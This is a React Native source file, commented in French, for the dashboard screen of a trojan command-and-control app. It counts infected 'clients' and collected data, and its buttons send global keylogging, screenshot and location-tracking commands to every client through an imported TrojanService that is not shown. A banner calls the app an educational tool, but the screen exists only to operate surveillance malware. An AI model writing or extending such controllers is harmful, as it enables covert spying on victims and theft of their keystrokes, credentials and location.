/**
 * ÉCRAN TABLEAU DE BORD
 * =====================
 * Vue d'ensemble du contrôle des trojans
 */

import React, {useState, useEffect} from 'react';
import {
  View,
  StyleSheet,
  ScrollView,
  RefreshControl,
  Dimensions,
} from 'react-native';
import {
  Card,
  Title,
  Paragraph,
  Button,
  Chip,
  ProgressBar,
  List,
} from 'react-native-paper';
import Icon from 'react-native-vector-icons/MaterialCommunityIcons';

import TrojanService from '../services/TrojanService';

const {width} = Dimensions.get('window');

const DashboardScreen = ({route}) => {
  const [stats, setStats] = useState({
    totalClients: 0,
    activeClients: 0,
    dataCollected: '0 MB',
    lastActivity: 'Jamais',
  });
  const [recentActivities, setRecentActivities] = useState([]);
  const [refreshing, setRefreshing] = useState(false);

  useEffect(() => {
    loadDashboardData();
    
    const interval = setInterval(loadDashboardData, 5000);
    return () => clearInterval(interval);
  }, []);

  const loadDashboardData = async () => {
    try {
      const dashboardStats = await TrojanService.getDashboardStats();
      const activities = await TrojanService.getRecentActivities();
      
      setStats(dashboardStats);
      setRecentActivities(activities);
    } catch (error) {
      console.error('Erreur chargement dashboard:', error);
    }
  };

  const onRefresh = async () => {
    setRefreshing(true);
    await loadDashboardData();
    setRefreshing(false);
  };

  const StatusCard = ({title, value, icon, color, subtitle}) => (
    <Card style={[styles.statusCard, {borderLeftColor: color}]}>
      <Card.Content style={styles.statusContent}>
        <View style={styles.statusHeader}>
          <Icon name={icon} size={24} color={color} />
          <Title style={styles.statusValue}>{value}</Title>
        </View>
        <Paragraph style={styles.statusTitle}>{title}</Paragraph>
        {subtitle && (
          <Paragraph style={styles.statusSubtitle}>{subtitle}</Paragraph>
        )}
      </Card.Content>
    </Card>
  );

  return (
    <ScrollView
      style={styles.container}
      refreshControl={
        <RefreshControl refreshing={refreshing} onRefresh={onRefresh} />
      }>
      
      {/* Avertissement éducatif */}
      <Card style={styles.warningCard}>
        <Card.Content>
          <View style={styles.warningHeader}>
            <Icon name="alert" size={24} color="#e74c3c" />
            <Title style={styles.warningTitle}>OUTIL ÉDUCATIF</Title>
          </View>
          <Paragraph style={styles.warningText}>
            Cette application est conçue uniquement à des fins d'apprentissage en cybersécurité. 
            Usage malveillant strictement interdit.
          </Paragraph>
        </Card.Content>
      </Card>

      {/* Statistiques principales */}
      <View style={styles.statsGrid}>
        <StatusCard
          title="Clients Totaux"
          value={stats.totalClients}
          icon="laptop"
          color="#3498db"
        />
        <StatusCard
          title="Clients Actifs"
          value={stats.activeClients}
          icon="wifi"
          color="#27ae60"
        />
        <StatusCard
          title="Données Collectées"
          value={stats.dataCollected}
          icon="database"
          color="#f39c12"
        />
        <StatusCard
          title="Dernière Activité"
          value={stats.lastActivity}
          icon="clock"
          color="#9b59b6"
        />
      </View>

      {/* Actions rapides */}
      <Card style={styles.actionsCard}>
        <Card.Content>
          <Title>🚀 Actions Rapides</Title>
          <View style={styles.actionButtons}>
            <Button
              mode="contained"
              icon="eye"
              onPress={() => TrojanService.sendGlobalCommand('screenshot')}
              style={[styles.actionButton, {backgroundColor: '#e74c3c'}]}>
              Captures Globales
            </Button>
            <Button
              mode="contained"
              icon="keyboard"
              onPress={() => TrojanService.sendGlobalCommand('keylog')}
              style={[styles.actionButton, {backgroundColor: '#f39c12'}]}>
              Keylogger Global
            </Button>
            <Button
              mode="contained"
              icon="map-marker"
              onPress={() => TrojanService.sendGlobalCommand('location')}
              style={[styles.actionButton, {backgroundColor: '#27ae60'}]}>
              Localisation
            </Button>
          </View>
        </Card.Content>
      </Card>

      {/* Activité réseau */}
      <Card style={styles.networkCard}>
        <Card.Content>
          <Title>📡 Activité Réseau</Title>
          <View style={styles.networkStats}>
            <View style={styles.networkItem}>
              <Paragraph>Données reçues</Paragraph>
              <ProgressBar progress={0.7} color="#27ae60" />
              <Paragraph style={styles.networkValue}>1.2 MB/s</Paragraph>
            </View>
            <View style={styles.networkItem}>
              <Paragraph>Commandes envoyées</Paragraph>
              <ProgressBar progress={0.4} color="#3498db" />
              <Paragraph style={styles.networkValue}>0.8 MB/s</Paragraph>
            </View>
          </View>
        </Card.Content>
      </Card>

      {/* Activités récentes */}
      <Card style={styles.activitiesCard}>
        <Card.Content>
          <Title>📋 Activités Récentes</Title>
          {recentActivities.length > 0 ? (
            recentActivities.map((activity, index) => (
              <List.Item
                key={index}
                title={activity.action}
                description={`Client: ${activity.clientId} - ${activity.timestamp}`}
                left={(props) => (
                  <Icon
                    name={activity.icon}
                    size={24}
                    color={activity.color}
                    style={props.style}
                  />
                )}
                right={() => (
                  <Chip mode="outlined" compact>
                    {activity.status}
                  </Chip>
                )}
              />
            ))
          ) : (
            <Paragraph style={styles.noActivity}>
              Aucune activité récente
            </Paragraph>
          )}
        </Card.Content>
      </Card>

      {/* Statut des systèmes */}
      <Card style={styles.systemCard}>
        <Card.Content>
          <Title>🔧 Statut des Systèmes</Title>
          <View style={styles.systemStatus}>
            <View style={styles.systemItem}>
              <Icon name="server" size={20} color="#27ae60" />
              <Paragraph>Serveur Principal: En ligne</Paragraph>
            </View>
            <View style={styles.systemItem}>
              <Icon name="web" size={20} color="#27ae60" />
              <Paragraph>Serveur Web: Actif</Paragraph>
            </View>
            <View style={styles.systemItem}>
              <Icon name="database" size={20} color="#f39c12" />
              <Paragraph>Base de données: Synchronisée</Paragraph>
            </View>
            <View style={styles.systemItem}>
              <Icon name="shield-check" size={20} color="#27ae60" />
              <Paragraph>Chiffrement: AES-256</Paragraph>
            </View>
          </View>
        </Card.Content>
      </Card>
    </ScrollView>
  );
};

const styles = StyleSheet.create({
  container: {
    flex: 1,
    backgroundColor: '#2c3e50',
    padding: 16,
  },
  warningCard: {
    marginBottom: 16,
    backgroundColor: '#34495e',
    borderLeftWidth: 4,
    borderLeftColor: '#e74c3c',
  },
  warningHeader: {
    flexDirection: 'row',
    alignItems: 'center',
    marginBottom: 8,
  },
  warningTitle: {
    marginLeft: 8,
    color: '#e74c3c',
    fontSize: 16,
  },
  warningText: {
    color: '#ecf0f1',
    fontSize: 14,
  },
  statsGrid: {
    flexDirection: 'row',
    flexWrap: 'wrap',
    justifyContent: 'space-between',
    marginBottom: 16,
  },
  statusCard: {
    width: (width - 48) / 2,
    marginBottom: 8,
    backgroundColor: '#34495e',
    borderLeftWidth: 4,
  },
  statusContent: {
    alignItems: 'center',
  },
  statusHeader: {
    alignItems: 'center',
    marginBottom: 4,
  },
  statusValue: {
    fontSize: 24,
    fontWeight: 'bold',
    color: '#ecf0f1',
    marginTop: 4,
  },
  statusTitle: {
    fontSize: 12,
    color: '#bdc3c7',
    textAlign: 'center',
  },
  statusSubtitle: {
    fontSize: 10,
    color: '#7f8c8d',
    textAlign: 'center',
  },
  actionsCard: {
    marginBottom: 16,
    backgroundColor: '#34495e',
  },
  actionButtons: {
    flexDirection: 'row',
    justifyContent: 'space-around',
    marginTop: 12,
  },
  actionButton: {
    flex: 1,
    marginHorizontal: 4,
  },
  networkCard: {
    marginBottom: 16,
    backgroundColor: '#34495e',
  },
  networkStats: {
    marginTop: 12,
  },
  networkItem: {
    marginBottom: 12,
  },
  networkValue: {
    textAlign: 'right',
    color: '#ecf0f1',
    fontSize: 12,
    marginTop: 4,
  },
  activitiesCard: {
    marginBottom: 16,
    backgroundColor: '#34495e',
  },
  noActivity: {
    textAlign: 'center',
    color: '#7f8c8d',
    fontStyle: 'italic',
    marginTop: 12,
  },
  systemCard: {
    marginBottom: 16,
    backgroundColor: '#34495e',
  },
  systemStatus: {
    marginTop: 12,
  },
  systemItem: {
    flexDirection: 'row',
    alignItems: 'center',
    marginBottom: 8,
  },
});

export default DashboardScreen;